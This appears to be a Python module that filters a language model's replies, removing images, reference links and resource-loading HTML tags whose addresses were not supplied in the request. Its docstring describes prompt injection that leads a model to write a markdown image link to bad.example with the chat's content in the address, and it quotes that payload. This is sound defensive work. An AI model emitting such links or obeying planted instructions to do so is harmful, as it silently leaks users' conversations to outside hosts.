"""Stops data from leaving through a picture.

A planted order can make a model write ![](https://bad.example/x.png?d=<your chat>). Nobody has to
click: showing the reply loads the picture, and the address carries the data away. A model has no
reason to make up a picture's address, so only ones that it was given may stay.
"""

import json
import re
from html import unescape
from typing import Any
from urllib.parse import urlsplit

_ADDRESS = re.compile(r"(?:https?:)?//[^\s\"'<>\\)\]]+", re.I)
_HOST = re.compile(r"\b(?:[a-z0-9-]+\.)+[a-z]{2,}\b", re.I)
_TARGET = re.compile(r"\]\(\s*<?(?P<address>[^\s)>]*)(?:[^)]*\))?")
_NAMED = re.compile(r"(?m)^([ >]{0,9}\[[^\]\n]+\]):(\s*<?([^\s>]+))")  # [name]: address
_LOADS = r"(?:img|image|source|video|audio|iframe|frame|embed|object|link|input|script|track)"
_TAG = re.compile(rf"<{_LOADS}[\s/](?:[^>\"']|\"[^\"]*\"|'[^']*')*>", re.I)
_FROM = re.compile(
    r"[\s/\"'](src|srcset|poster|data|(?:xlink:)?href)\s*=\s*(\"[^\"]*\"|'[^']*'|[^\s>]+)", re.I
)
_HALF_TAG = re.compile(
    rf"<(?:[a-z]{{0,6}}|{_LOADS}[\s/](?:[^>\"']|\"[^\"]*\"|'[^']*')*(?:\"[^\"]*|'[^']*)?)$", re.I
)
_HALF_NAMED = re.compile(r"(?:^|\n)[ >]{0,9}\[[^\]\n]*(?:\](?::\s*[^\s>]*)?)?$")
_FAR = 2000
_EXAMPLES = {"example.com", "example.org", "example.net"}  # they belong to nobody


class Pictures:
    """The pictures a reply may show, for one request."""

    def __init__(self, body: dict):
        items = body.get("messages") or body.get("input") or []
        items = items if isinstance(items, list) else []
        ours = [body.get("system"), body.get("instructions")]
        ours += [i.get("content") for i in items if i.get("role") in ("system", "developer")]
        self.hosts = {host.lower() for host in _HOST.findall(_text(ours))} | _EXAMPLES
        self.given = set(_ADDRESS.findall(_text(body)))
        self.removed: set[str] = set()

    def _known(self, address: str) -> bool:
        # The way a browser reads it: &#47; and \ are slashes, and line breaks don't count.
        address = re.sub(r"[\x00-\x20]", "", unescape(address)).replace("\\", "/")
        if address in self.given or not re.match(r"[a-z][a-z0-9+.-]*:|//", address, re.I):
            return True  # the second is a file of the app itself
        if re.match(r"(?:data|blob|cid|attachment):", address, re.I):
            return True
        try:
            return (urlsplit(address).hostname or "") in self.hosts
        except ValueError:
            return False

    def check(self, text: str) -> str:
        return self._marked(_NAMED.sub(self._name, _TAG.sub(self._tag, text)))

    def _tag(self, hit: re.Match) -> str:
        for name, value in _FROM.findall(hit[0]):
            listed = value.strip("\"'").split(",") if name.lower() == "srcset" else [value]
            for address in listed:
                address = address.strip("\"' ")
                if name.lower() == "srcset":
                    address = (address.split() or [""])[0]
                if not self._known(address):
                    self.removed.add(address)
                    return ""
        return hit[0]

    def _name(self, hit: re.Match) -> str:
        """![x][name] would load it. Without the colon it's only text."""
        return hit[0] if self._known(hit[3]) else hit[1] + hit[2]

    def _marked(self, text: str) -> str:
        out, last = [], 0
        for hit in _TARGET.finditer(text):
            start = _opening(text, hit.start())
            if start < max(last, 1) or text[start - 1] != "!" or self._known(hit["address"]):
                continue
            self.removed.add(hit["address"])
            out += [text[last : start - 1], text[start + 1 : hit.start()]]
            last = hit.end()
        return "".join(out) + text[last:] if out else text


def _opening(text: str, end: int) -> int:
    """The [ that belongs to the ] at this place, or -1."""
    depth = 0
    for at in range(end, max(-1, end - _FAR), -1):
        if text[at] in "[]" and (at == end or text[at - 1 : at] != "\\"):
            depth += 1 if text[at] == "]" else -1
            if not depth:
                return at
    return -1


def _closing(text: str, start: int) -> int:
    """The ] that belongs to the [ at this place, or -1 if it's still to come."""
    depth = 0
    for at in range(start, len(text)):
        if text[at] in "[]" and text[at - 1 : at] != "\\":
            depth += 1 if text[at] == "[" else -1
            if not depth:
                return at
    return -1


def ready(text: str) -> tuple[str, str]:
    """Splits a stream's text into what can be shown and what may be half a picture."""
    cuts = [hit.start() for half in (_HALF_TAG, _HALF_NAMED) if (hit := half.search(text))]
    if text.endswith("!"):
        cuts.append(len(text) - 1)
    for hit in re.finditer(r"!\[", text):
        end = _closing(text, hit.start() + 1)
        rest = text[end + 1 :]
        if end < 0 or not rest or (rest[0] == "(" and ")" not in rest):
            cuts.append(hit.start())
            break
    at = min(cuts, default=len(text))
    if len(text) - at > _FAR:  # no real picture is this long, so it's made into plain text
        plain = re.sub(r"!(?=\[|$)|<", "", text[at:]).replace("]:", "]")
        return text[:at] + plain, ""
    return text[:at], text[at:]


def _text(value: Any) -> str:
    return json.dumps(value, ensure_ascii=False)
